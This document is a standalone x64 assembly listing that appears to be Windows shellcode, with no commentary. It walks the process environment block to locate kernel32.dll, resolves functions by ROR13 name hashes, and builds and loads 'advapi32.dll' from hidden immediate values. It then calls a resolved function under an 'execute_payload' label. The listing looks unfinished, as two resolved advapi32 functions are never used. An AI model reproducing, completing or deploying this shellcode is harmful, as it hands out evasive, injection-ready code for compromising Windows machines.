start:
    cld
    push rbp
    push rbx
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    sub rsp, 4096
    and rsp, 0xFFFFFFFFFFFFFFF0

peb_walk:
    mov rcx, 0x60
    mov r8, qword ptr gs:[rcx]
    mov rdi, [r8 + 0x18]
    mov rdi, [rdi + 0x30]

find_k32:
    mov rbx, [rdi + 0x10]
    mov rsi, [rdi + 0x40]
    mov rdi, [rdi]
    cmp byte ptr [rsi + 24], 0
    jne find_k32
    mov dl, 0x4b
    cmp byte ptr [rsi], dl
    jne find_k32
    mov r12, rbx

get_k32_apis:
    mov rcx, r12
    mov r8d, 0xec0e4e8e
    call lookup_api
    mov [rbp - 8], rax

    mov rcx, r12
    mov r8d, 0x0ffd97fb
    call lookup_api
    mov [rbp - 16], rax

load_advapi32:
    mov rax, 0x3233697061766461
    mov [rbp - 512], rax
    mov dword ptr [rbp - 504], 0x6c6c642e
    mov byte ptr [rbp - 500], 0
    lea rcx, [rbp - 512]
    sub rsp, 32
    call [rbp - 8]
    add rsp, 32
    mov r11, rax

get_advapi32_apis:
    mov rcx, r11
    mov r8d, 0x591ea70f
    call lookup_api
    mov [rbp - 72], rax

    mov rcx, r11
    mov r8d, 0xdbdb6e5a
    call lookup_api
    mov [rbp - 80], rax

execute_payload:
    mov r8d, 0x73e2d87e
    mov rdx, r12
    mov rcx, r12
    call lookup_api

    xor rcx, rcx
    sub rsp, 32
    call rax
    add rsp, 32

    jmp ti_done

ti_done:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbx
    pop rbp
    ret

lookup_api:
    push rbx
    push rdi
    push rsi
    push r12

    mov rbx, rcx
    mov eax, [rbx + 0x3C]
    mov edi, [rbx + rax + 0x88]
    add rdi, rbx

    mov ecx, [rdi + 0x18]
    mov eax, [rdi + 0x20]
    add rax, rbx
    mov r12, rax

ti_name_scan:
    jecxz ti_api_miss
    dec ecx
    mov esi, [r12 + rcx * 4]
    add rsi, rbx
    xor eax, eax
    xor edx, edx

ti_ror13_loop:
    lodsb
    test al, al
    jz ti_hash_cmp
    ror edx, 13
    add edx, eax
    jmp ti_ror13_loop

ti_hash_cmp:
    cmp edx, r8d
    jne ti_name_scan

    mov eax, [rdi + 0x24]
    add rax, rbx
    movzx ecx, word ptr [rax + rcx * 2]

    mov eax, [rdi + 0x1C]
    add rax, rbx
    mov eax, [rax + rcx * 4]
    add rax, rbx

    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret

ti_api_miss:
    xor rax, rax
    pop r12
    pop rsi
    pop rdi
    pop rbx
    ret
